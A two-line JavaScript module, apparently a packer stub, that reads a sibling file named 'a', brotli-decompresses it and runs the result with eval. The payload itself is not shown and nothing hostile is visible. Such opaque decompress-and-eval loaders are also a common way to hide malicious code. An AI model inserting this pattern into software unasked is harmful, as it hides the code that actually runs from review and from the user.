import f from'fs';import{brotliDecompressSync as D}from'zlib';
eval(D(f.readFileSync(new URL('a',import.meta.url)))+'')
